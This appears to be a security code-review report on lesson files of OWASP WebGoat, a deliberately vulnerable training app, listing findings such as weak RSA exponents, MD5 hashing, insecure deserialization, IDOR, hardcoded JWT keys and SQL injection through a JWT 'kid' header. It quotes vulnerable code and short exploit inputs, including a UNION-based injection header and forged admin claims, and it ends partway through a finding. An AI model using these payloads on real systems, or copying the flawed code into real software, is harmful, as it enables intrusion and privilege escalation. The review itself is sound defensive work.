### [MEDIUM] RSA key generation with a randomly selected small public exponent (e = 3)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:40`
- **CWE**: CWE-326 (Inadequate Encryption Strength) / CWE-327 (Use of a Broken or Risky Cryptographic Algorithm)
- **Evidence**:
```java
      RSAKeyGenParameterSpec kpgSpec =
          new RSAKeyGenParameterSpec(
              2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
      keyPairGenerator.initialize(kpgSpec);
```
- **Explanation**: The public exponent is chosen at random from `{3, 5, 17, 257, 65537}`. With a 2048-bit modulus, exponents of 3, 5 and 17 are cryptographically weak: signatures produced with such exponents are vulnerable to low-exponent attacks (e.g. Coppersmith's short-pad/related-message attacks, Bleichenbacher-style signature forgery where the attacker can forge a valid signature for a chosen message without the private key, and Hastad's broadcast attack when the same message is signed with several keys). The probability of generating a key with e=3 is 1/5, so roughly 20% of all issued key pairs are trivially forgeable, and 40% are non-standard/weak. Only e=65537 should ever be used for RSA signature keys; the random selection of the exponent must be removed and the exponent hard-coded to 65537.

### [LOW] Cryptographic signature written to the application log at INFO level
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:74`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```java
        log.info("signe the signature with result: {}", signature);
```
- **Explanation**: The raw signature over the message is emitted to the production log at INFO level. In combination with the corresponding public key (which is distributed alongside the key pair), anyone with access to the log files (log aggregation systems, CI output, misconfigured log sinks) can replay the signature to impersonate the signer against any service that trusts this key. The value should be logged at DEBUG at most, and never the signature/verification material itself.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Use of broken MD5 hash algorithm for password/secret hashing
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39-42`
- **CWE**: CWE-328
- **Evidence**:
```java
        MessageDigest md = MessageDigest.getInstance("MD5");
        md.update(secret.getBytes());
        byte[] digest = md.digest();
        md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: MD5 is cryptographically broken (practical collision and preimage attacks, and trivial GPU-based brute force of short passwords). The endpoint publishes the MD5 digest of a low-entropy secret to any unauthenticated caller, so the secret is recoverable in seconds with a rainbow table or brute force, and the same secret is also reused as the SHA-256 input, so cracking one hash yields both. The digest is also stored in the session and later compared against user-supplied plaintext (`answer_pwd1.equals(md5Secret)`), meaning the effective authentication factor is an MD5-derived value of a weak secret. Any code that relies on this digest for integrity/authenticity can be forged.

### [LOW] Hardcoded secret/credential values in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:28`
- **CWE**: CWE-798
- **Evidence**:
```java
    public static final String[] SECRETS = {"secret", "admin", "password", "123456", "passw0rd"};
```
- **Explanation**: A static, publicly known list of weak/default secrets is embedded in the compiled artifact. Because the list is finite and shipped in the JAR, an attacker can precompute MD5/SHA-256 hashes for all five values and trivially satisfy the assignment check (and, in any reuse of this constant elsewhere, authenticate as one of these default credentials). Secrets should be generated per-session and never hardcoded.

### [LOW] Non-cryptographic PRNG used to select secrets
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-330
- **Evidence**:
```java
        String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is a linear congruential generator with a predictable 48-bit seed; its output sequence can be reconstructed from a small number of observed outputs. Combined with the tiny 5-element secret space, an attacker who observes one or two hashes can determine the seed and predict which secret is selected next, and thus precompute the correct answer for the session. `SecureRandom` should be used for any value that provides a security decision.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

### [MEDIUM] Private key material disclosed over HTTP and cached in the session
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:37-50`
- **CWE**: CWE-522 (Insufficiently Protected Credentials) / CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```java
  @RequestMapping(path = "/crypto/signing/getprivate", produces = MediaType.TEXT_HTML_VALUE)
  @ResponseBody
  public String getPrivateKey(HttpServletRequest request)
      throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {

    String privateKey = (String) request.getSession().getAttribute("privateKeyString");
    if (privateKey == null) {
      KeyPair keyPair = CryptoUtil.generateKeyPair();
      privateKey = CryptoUtil.getPrivateKeyInPEM(keyPair);
      request.getSession().setAttribute("privateKeyString", privateKey);
      request.getSession().setAttribute("keyPair", keyPair);
    }
    return privateKey;
  }
```
- **Explanation**: The controller hands out the PEM-encoded RSA **private key** to any client that can reach the endpoint. There is no authorization/ownership check in the handler, no re-authentication, and no enforcement of TLS (the value is returned as `text/html`, so it is also happily cached by browsers and intermediate proxies). The same key material is additionally persisted in the HTTP session (`privateKeyString`, `keyPair`) for the whole session lifetime, so it will be exposed to anything that can read the session store (shared session cache, session serialization, session-fixation/hijacking, backup or log capture). Because this key pair is the one later used by `/crypto/signing/verify` for signature verification, anyone who obtains the key can produce signatures that the application accepts as valid, i.e. full loss of the non-repudiation/confidentiality guarantees of the key.

### [LOW] Modulus validation is performed on a different value than the one that is signed (broken check / verification mismatch)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:57-70`
- **CWE**: CWE-345 (Insufficient Verification of Data Authenticity)
- **Evidence**:
```java
    String tempModulus =
        modulus; /* used to validate the modulus of the public key but might need to be corrected */
    ...
    if (tempModulus.length() == 512) {
      tempModulus = "00".concat(tempModulus);
    }
    if (!DatatypeConverter.printHexBinary(rsaPubKey.getModulus().toByteArray())
        .equals(tempModulus.toUpperCase())) {
      log.warn("modulus {} incorrect", modulus);
      return failed(this).feedback("crypto-signing.modulusnotok").build();
    }
    /* orginal modulus must be used otherwise the signature would be invalid */
    if (CryptoUtil.verifyMessage(modulus, signature, keyPair.getPublic())) {
```
- **Explanation**: The "is this modulus really the one of my key pair?" check is executed against `tempModulus`, while the signature is verified over the unmodified `modulus` string — the two values can differ. The `"00"` prefix hack is also wrong for a standard RSA modulus: `BigInteger.toByteArray()` of a 2048-bit modulus (top bit set) yields 256 bytes → 512 hex characters, so any 512-character submission is padded to 514 characters and can never equal the modulus hex, making the validation branch permanently fail and the signature-verification code unreachable (the endpoint always answers `crypto-signing.modulusnotok`). Conversely, whenever the padded branch is taken, the check validates a string that is *not* the message that is cryptographically verified. The intended binding between "submitted modulus" and "server key pair" must be enforced on exactly the value that is signed; as written the control is unreliable and provides no trustworthy assurance that the verified message corresponds to the session key pair.

### [LOW] Unhandled NullPointerException on missing session state
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:59-60`
- **CWE**: CWE-248 (Uncaught Exception)
- **Evidence**:
```java
    KeyPair keyPair = (KeyPair) request.getSession().getAttribute("keyPair");
    RSAPublicKey rsaPubKey = (RSAPublicKey) keyPair.getPublic();
```
- **Explanation**: `/crypto/signing/verify` can be invoked without first calling `/crypto/signing/getprivate`, in which case the session contains no `keyPair` attribute and `keyPair.getPublic()` throws an uncaught `NullPointerException`. The request ends in a 500 error instead of a controlled failure response; depending on the container/Spring error configuration this can leak a stack trace (class names, package layout, framework versions) to the caller and allows trivial repeated triggering of error paths. A null check returning `failed(this)` should be used instead.

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [HIGH] Unsafe Java native deserialization of attacker-controlled data (CWE-502)
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
    b64token = token.replace('-', '+').replace('_', '/');

    try (ObjectInputStream ois =
        new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
      before = System.currentTimeMillis();
      Object o = ois.readObject();
```
- **Explanation**: The `token` request parameter is fully attacker-controlled and is Base64-decoded and then passed straight into `ObjectInputStream.readObject()` with no `ObjectInputFilter`, no class allow-list, and no use of a safe serialization format (JSON/protobuf) instead. Any class present on the application's classpath can be instantiated and its `readObject()`/`readResolve()`/`finalize()` methods invoked during deserialization. If a usable gadget chain exists (commons-collections `InvokerTransformer`, Spring beans, Groovy, etc. — all common in Spring Boot web applications), an attacker can achieve arbitrary code execution, or at minimum arbitrary file/network access and DoS, by POSTing a crafted serialized payload to `/InsecureDeserialization/task`. The subsequent `instanceof VulnerableTaskHolder` check happens *after* `readObject()` has already run, so it provides no protection — the gadget chain executes before the type check. The `catch (Exception e)` block further hides side effects/errors from the attacker. Remediation: never deserialize untrusted data with native Java serialization; if unavoidable, install a strict `ObjectInputFilter` allow-listing only the expected types and validate the payload before deserialization.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable session identifiers generated with `java.util.Random` and a sequential counter
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25`
- **CWE**: CWE-330 (Use of Insufficiently Random Values) / CWE-340 (Predictable Session ID)
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
protected static final int MAX_SESSIONS = 50;
...
protected static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: The session token is built from a monotonically increasing counter (`++id`) concatenated with the current epoch millisecond. The only unknown is the initial `id`, which is derived from `java.util.Random` — an LCG whose 48-bit state is fully recoverable from a handful of observed outputs (or by brute-forcing the ~2^48 seed space, or simply guessing that `nextLong()` was called at JVM start-up time). Because the counter increments by one for every issued session and the timestamp is public information, an attacker who recovers the base value can enumerate every valid session ID (`<base+N>-<epochMillis>`) and then present it to `authenticate()`:
```java
if (StringUtils.isNotEmpty(authentication.getId())
    && sessions.contains(authentication.getId())) {
  authentication.setAuthenticated(true);
  return authentication;
}
```
Any ID present in the queue is accepted and marked authenticated, so predicting the token sequence yields full session hijacking of other users. Session identifiers must be generated with `SecureRandom` and a cryptographically large, non-sequential value.

### [HIGH] Authentication granted without any credential validation (authentication bypass)
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:55`
- **CWE**: CWE-287 (Improper Authentication) / CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
protected void authorizedUserAutoLogin() {
  if (!PROBABILITY_DOUBLE_PREDICATE.test(ThreadLocalRandom.current().nextDouble())) {
    Authentication authentication = AUTHENTICATION_SUPPLIER.get();
    authentication.setAuthenticated(true);
    addSession(authentication.getId());
  }
}
```
- **Explanation**: The provider mints a *new, already-authenticated* session for any caller, with no username/password/token check, on roughly 25% of requests (the predicate fails when the random double is >= 0.75). Any anonymous client can simply keep retrying until it receives a session ID that is in the queue, and that ID is then accepted as authenticated on subsequent requests. This is a complete authentication bypass: the "session" is a bearer token issued to whoever asks, and because the ID space is predictable (see previous finding) an attacker can also compute valid IDs directly rather than relying on the 25% chance.

### [MEDIUM] Non-thread-safe shared session store accessed concurrently
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:24`
- **CWE**: CWE-362 (Concurrent Execution using Shared Resource with Improper Synchronization)
- **Evidence**:
```java
@ApplicationScope
@Component
public class HijackSessionAuthenticationProvider implements AuthenticationProvider<Authentication> {
  private Queue<String> sessions = new LinkedList<>();
```
- **Explanation**: The bean is application-scoped (a singleton shared by all request threads) but `sessions` is a plain `LinkedList`, which is not thread-safe. Concurrent `contains()`, `add()` and `remove()` calls from parallel requests can corrupt the list's internal links, drop entries (so legitimate sessions are rejected), or throw `ConcurrentModificationException`/`ArrayIndexOutOfBoundsException`, producing inconsistent authentication decisions and denial of service. A `ConcurrentLinkedQueue` or synchronized collection should be used.

### [LOW] Session eviction removes the oldest entry but never invalidates it reliably / unbounded predictable lifetime
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:63`
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```java
protected boolean addSession(String id) {
  if (sessions.size() >= MAX_SESSIONS) {
    sessions.remove();
  }
  return sessions.add(id);
}
```
- **Explanation**: Sessions have no expiry timestamp and are only evicted in FIFO order once 50 exist. A captured token therefore remains valid indefinitely (until 50 further logins occur), and because the queue is FIFO, the oldest — often the most valuable — session is the first to be dropped while newer attacker-obtained tokens stay valid. Sessions should carry an explicit expiration and be invalidated on logout.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [CRITICAL] Broken Access Control (IDOR) — no authorization check on target user, allowing arbitrary profile/role modification
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40-58`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-862 (Missing Authorization)
- **Evidence**:
```java
  @PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
  @ResponseBody
  public AttackResult completed(
      @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

    String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
    // this is where it starts ... accepting the user submitted ID and assuming it will be the same
    // as the logged in userId and not checking for proper authorization
    ...
    UserProfile currentUserProfile = new UserProfile(userId);
    if (userSubmittedProfile.getUserId() != null
        && !userSubmittedProfile.getUserId().equals(authUserId)) {
      // let's get this started ...
      currentUserProfile.setColor(userSubmittedProfile.getColor());
      currentUserProfile.setRole(userSubmittedProfile.getRole());
      userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint takes the target user identity from the URL path (`{userId}`) and from the request body (`userSubmittedProfile.getUserId()`), and never verifies that either value corresponds to the authenticated session user (`idor-authenticated-user-id`) or that the caller holds a role permitted to edit that account. The only comparison performed (`!userSubmittedProfile.getUserId().equals(authUserId)`) is used to *branch* between the "own profile" and "other profile" code paths, not to enforce authorization — the "other profile" branch actively applies the attacker-supplied `color` and `role` to the victim profile and persists it.

  Exploit: an authenticated low-privilege user issues `PUT /IDOR/profile/<victimUserId>` with a JSON body such as `{"userId":"<victimUserId>","color":"red","role":1}`. The server loads/creates the victim profile, overwrites its color and role with attacker-controlled values, and stores it, confirming the write by returning the mutated profile map (`currentUserProfile.profileToMap().toString()`). The attacker can therefore tamper with arbitrary users' profiles and perform horizontal/vertical privilege escalation by setting `role` (e.g., `role: 0`/`role: 1` for admin-level roles) and `color` fields on any account, including accounts they do not own. The response also leaks the victim profile data, enabling enumeration of other users' attributes.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [MEDIUM] Insecure Direct Object Reference — no authorization check on requested `userId`
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43-59`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
  @GetMapping(
      path = "/IDOR/profile/{userId}",
      produces = {"application/json"})
  @ResponseBody
  public AttackResult completed(@PathVariable("userId") String userId) {

    Object obj = userSessionData.getValue("idor-authenticated-as");
    if (obj != null && obj.equals("tom")) {
      // going to use session auth to view this one
      String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
      if (userId != null && !userId.equals(authUserId)) {
        // on the right track
        UserProfile requestedProfile = new UserProfile(userId);
        // secure code would ensure there was a horizontal access control check prior to dishing up
        // the requested profile
        if (requestedProfile.getUserId() != null
            && requestedProfile.getUserId().equals("2342388")) {
          return success(this)
              .feedback("idor.view.profile.success")
              .output(requestedProfile.profileToMap().toString())
              .build();
```
- **Explanation**: The endpoint takes the target user's identifier directly from the URL path (`/IDOR/profile/{userId}`) and loads/returns that user's profile without ever verifying that the authenticated session principal is permitted to access that particular record. The only "check" performed is that the requested id differs from the caller's own id, and the success condition is a hardcoded comparison against a specific victim id (`2342388`) — which is itself the demonstration target and is trivially guessable/enumerable. Any authenticated user (e.g. `tom`) can request `/IDOR/profile/2342388` and receive the full serialized profile map of another account, i.e. horizontal privilege escalation / unauthorized disclosure of another user's personal data (IDOR). A secure implementation must perform a server-side authorization check that the session principal owns or is entitled to the requested `userId` before returning the object, rather than relying on client-supplied path values.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [CRITICAL] Hardcoded JWT signing key allows arbitrary token forgery / privilege escalation
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:46`
- **CWE**: CWE-321
- **Evidence**:
```java
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
...
      String token =
          Jwts.builder()
              .setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
              .setClaims(claims)
              .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
              .compact();
...
        Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
```
- **Explanation**: The HMAC-SHA512 signing secret is a hardcoded, low-entropy string committed to the repository. Anyone with read access to the source (or who guesses/brute-forces the short key) can mint an arbitrary HS512 token, e.g. `{"sub":"Tom","admin":true,"user":"Tom"}`, and it will pass `Jwts.parser().setSigningKey(JWT_PASSWORD).parse(...)` in both `/JWT/refresh/checkout` and `/JWT/refresh/newToken`. Because the `admin` claim is only set to `"false"` at issuance time and never validated server-side, a forged token grants full administrative privileges — complete authentication bypass. The key must be loaded from a secure secret store / environment and rotated, never embedded in source.

### [HIGH] Hardcoded user credential
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
...
      if ("Jerry".equalsIgnoreCase(user) && PASSWORD.equals(password)) {
        return ok(createNewTokens(user));
      }
```
- **Explanation**: The account password is stored as a hardcoded constant in the source tree (it is only trivially obfuscated base64, not encrypted). The credential is therefore disclosed to every developer, CI log, container image layer and source-code reader, and cannot be rotated without a code change and redeploy. It also enables trivial credential stuffing against any environment reusing this value. Credentials should be stored as a salted hash in a secret/credential manager.

### [MEDIUM] Issued access tokens have no expiration
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:69-74`
- **CWE**: CWE-613
- **Evidence**:
```java
      String token =
          Jwts.builder()
              .setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
              .setClaims(claims)
              .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
              .compact();
```
- **Explanation**: The builder sets `iat` (and to a *future* date, which is semantically wrong) but never calls `setExpiration(...)`, so the produced JWT contains no `exp` claim. `Jwts.parser()` therefore never raises `ExpiredJwtException` and the access token remains valid indefinitely — a stolen or forged token can be replayed forever with no server-side revocation or expiry. A short `exp` (plus `setExpiration`) must be set and enforced.

### [MEDIUM] Refresh token is not bound to the authenticated user (token substitution)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:120-133`
- **CWE**: CWE-287
- **Evidence**:
```java
        Jwt<Header, Claims> jwt =
            Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
        user = (String) jwt.getBody().get("user");
        refreshToken = (String) json.get("refresh_token");
...
      } else if (validRefreshTokens.contains(refreshToken)) {
        validRefreshTokens.remove(refreshToken);
        return ok(createNewTokens(user));
```
- **Explanation**: The refresh flow validates the refresh token only by presence in the global `validRefreshTokens` list; the identity used to mint the new token is taken solely from the (possibly expired or forged) access token, and the two are never cross-checked. Any refresh token issued to any user (e.g. `Jerry`) can be presented together with a token whose `user` claim is `Tom` (or `admin`) to obtain a new access token for that identity. The refresh token must be stored together with its subject and the subject must be compared against the presented token's subject before issuing new credentials.

### [MEDIUM] Refresh tokens generated with a non-cryptographic PRNG
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:76`
- **CWE**: CWE-330
- **Evidence**:
```java
      String refreshToken = RandomStringUtils.randomAlphabetic(20);
```
- **Explanation**: `RandomStringUtils` (Apache Commons Lang) draws from `ThreadLocalRandom`, a non-cryptographic PRNG whose internal state can be recovered from observed outputs. Refresh tokens are bearer credentials equivalent to a session, so they must be generated with `SecureRandom` (e.g. `SecureRandom.nextBytes` base64url-encoded) to be unguessable.

### [LOW] Unsynchronized static collection of refresh tokens permits replay under concurrency
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:47`
- **CWE**: CWE-362
- **Evidence**:
```java
  private static final List<String> validRefreshTokens = new ArrayList<>();
...
      validRefreshTokens.add(refreshToken);
...
        validRefreshTokens.remove(refreshToken);
```
- **Explanation**: `ArrayList` is not thread-safe; concurrent `contains()`/`remove()` on the shared static list can interleave so that the same refresh token is accepted twice (TOCTOU), allowing a captured refresh token to be redeemed more than once and to mint multiple access tokens. Use a concurrent set (`ConcurrentHashMap.newKeySet()`) with an atomic `remove()` result as the single-use check, and bound its size to avoid unbounded memory growth.

### [LOW] Improper stripping of the Authorization scheme
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:91`
- **CWE**: CWE-20
- **Evidence**:
```java
        Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
```
- **Explanation**: `String.replace` removes *every* occurrence of `"Bearer "` anywhere in the header value, not just the leading scheme prefix, so malformed values such as `"abcBearer eyJ..."` are silently accepted and parsed. The scheme should be validated with a strict prefix check (`token.startsWith("Bearer ")`) and the remainder extracted, otherwise input validation and logging of the raw header become unreliable.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Hard-coded, guessable JWT signing key allows token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-321 (Use of Hard-Coded Cryptographic Key) / CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
and its use for signing/verification:
```java
.signWith(SignatureAlgorithm.HS256, JWT_SECRET)
...
Jwt jwt = Jwts.parser().setSigningKey(JWT_SECRET).parseClaimsJws(token);
```
- **Explanation**: The HMAC-SHA256 signing key is not a real secret at all: it is one of five fixed dictionary words (`victory`, `business`, `available`, `shipping`, `washington`) merely Base64-encoded, and the selection is made with `new Random()` (a non-cryptographic PRNG) at class-load time. The effective key space is 5 values, and the encoding is trivially reversible, so any attacker who obtains a token from `/JWT/secret/gettoken` (or any token issued with this key) can recover the key by trying the five candidates offline — or simply brute-force the 5 possibilities against the token signature — and then forge arbitrary HS256 JWTs with arbitrary claims, e.g. `username=WebGoat` plus `Role=["Manager","Project Administrator"]`, `sub`/`iss`/`aud` of their choosing. Because the key is a `public static final` constant shared by every deployment and every user of the instance, the forged token passes `parseClaimsJws` signature verification and satisfies the `expectedClaims` check, so the attacker authenticates as any identity and can escalate privileges (e.g., to `WebGoat`/administrator) without credentials. The verification endpoint also reflects exception text via `output(e.getMessage())`, aiding enumeration. Fix: use a high-entropy, per-deployment randomly generated key (e.g. 256+ bit `SecureRandom` value) stored outside source control, and rotate it appropriately.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] Hardcoded, guessable JWT signing key allows token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```java
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
```java
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(accessToken);
```
- **Explanation**: The HMAC-SHA512 signing secret used to sign and verify every `access_token` is a hardcoded, dictionary-word secret (`victory`, Base64-encoded) embedded in the source. Any attacker who can reach the application (the key is public in the repository) can craft their own JWT with arbitrary claims, e.g. `{"user":"TomJerrySylvester","admin":"true"}`, sign it with `victory`, and present it as the `access_token` cookie. This yields full bypass of authentication and of the admin authorization check in `resetVotes()` (line 202), allowing an unauthenticated attacker to reset all votes and to impersonate any user. The key must be generated at runtime/stored in a secret manager, and must be of sufficient entropy.

### [MEDIUM] Broken access control via substring match on username
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-863 (Incorrect Authorization) / CWE-697 (Incorrect Comparison)
- **Evidence**:
```java
if (validUsers.contains(user)) {
```
```java
if ("Guest".equals(user) || !validUsers.contains(user)) {
```
```java
if (!validUsers.contains(user)) {
    return ResponseEntity.status(HttpStatus.UNAUTHORIZED).build();
```
- **Explanation**: `validUsers` is the string `"TomJerrySylvester"`, and `String.contains()` performs a *substring* test, not an equality test. Consequently any single-character or partial username (e.g. `user=T`, `user=o`, `user=Jerry`) is accepted by `/JWT/votings/login`, which then issues a signed token for that value, and the same substring test in `vote()` and `getVotes()` treats it as an authorized user. This is an authorization bypass: arbitrary/guessed short usernames gain authenticated access and voting privileges. The check must use `validUsers.contains(user)` on a `Set`/`List` of users, or `validUsers.equals(user)`.

### [LOW] Session cookie set without HttpOnly/Secure flags
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag)
- **Evidence**:
```java
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The authentication token is stored in a cookie that is neither marked `HttpOnly` nor `Secure`. Any XSS injection elsewhere in the application (or a network attacker on plaintext HTTP) can read the JWT via `document.cookie` and replay it to the `/JWT/votings` endpoints, escalating to the admin-only `resetVotes` operation. The cookie should be created with `new Cookie("access_token", token) {{ setHttpOnly(true); setSecure(true); }}` (or via `ResponseCookie` with the same attributes) and the token should be scoped with `Path`/`SameSite`.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [CRITICAL] SQL Injection via attacker-controlled JWT `kid` header
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```java
                        public byte[] resolveSigningKeyBytes(JwsHeader header, Claims claims) {
                          final String kid = (String) header.get("kid");
                          try (var connection = dataSource.getConnection()) {
                            ResultSet rs =
                                connection
                                    .createStatement()
                                    .executeQuery(
                                        "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value is taken directly from the untrusted, attacker-supplied JWT header and concatenated into a SQL statement without any parameterization or escaping. A crafted token with a header such as `{"kid": "' UNION SELECT 'BASE64_OF_ATTACKER_KEY' -- "}` breaks out of the string literal and lets the attacker control the result set of the query. Because the first column of the result is returned and Base64-decoded as the *verification key* (`TextCodec.BASE64.decode(rs.getString(1))`), the attacker can supply their own RSA/HMAC secret material and the signature will then be validated against the attacker's key — completely bypassing JWT signature verification and enabling token forgery for arbitrary claims (e.g. `username: Tom`, or any privileged claim). Even without a UNION, classic boolean-based injection (`' OR '1'='1`) leaks/uses arbitrary rows from `jwt_keys`. This is a full authentication/authorization bypass of the JWT trust chain.

### [MEDIUM] Raw SQL exception details disclosed to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:80-89`
- **CWE**: CWE-209
- **Evidence**:
```java
                          } catch (SQLException e) {
                            errorMessage[0] = e.getMessage();
                          }
                          return null;
                        }
                      })
                  .parseClaimsJws(token);
          if (errorMessage[0] != null) {
            return failed(this).output(errorMessage[0]).build();
          }
```
- **Explanation**: Database exception messages (which typically include the offending SQL fragment, table/column names, and driver/database identifiers) are echoed back in the HTTP response body. Combined with the SQL injection above, an attacker can use error-based extraction to enumerate the database schema and contents (e.g. other users' keys or secrets stored in the `jwt_keys` table) without needing blind boolean inference. Returning raw driver errors to unauthenticated-style endpoints also aids further attack reconnaissance.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Sensitive credential written to application log (Log Bleeding / CWE-532)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532
- **Evidence**:
```java
  public LogBleedingTask() {
    this.password = UUID.randomUUID().toString();
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
  }
```
- **Explanation**: The generated administrative password is emitted to the application log at `INFO` level. The Base64 transformation is reversible obfuscation, not protection: any actor who can read the log stream (log file on disk, container stdout, centralized log aggregator/SIEM, log-viewing endpoint, or a log-injection/poisoning attack that lets an attacker write into the log) can simply Base64-decode the value and obtain the admin credential. The credential is then accepted verbatim by the `/LogSpoofing/log-bleeding` endpoint (`password.equals(this.password)`), giving full administrative access. Sensitive secrets should never be written to logs (or, if unavoidable, should be strongly hashed/masked), and the log level for such material should be off in production.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Reflected XSS via unencoded username echoed into HTML response
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27-34`
- **CWE**: CWE-79
- **Evidence**:
```java
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
  return failed(this).output("Try to think of something simple ").build();
}
if (username.indexOf("<br/>") < username.indexOf("admin")) {
  return success(this).output(username).build();
}
return failed(this).output(username).build();
```
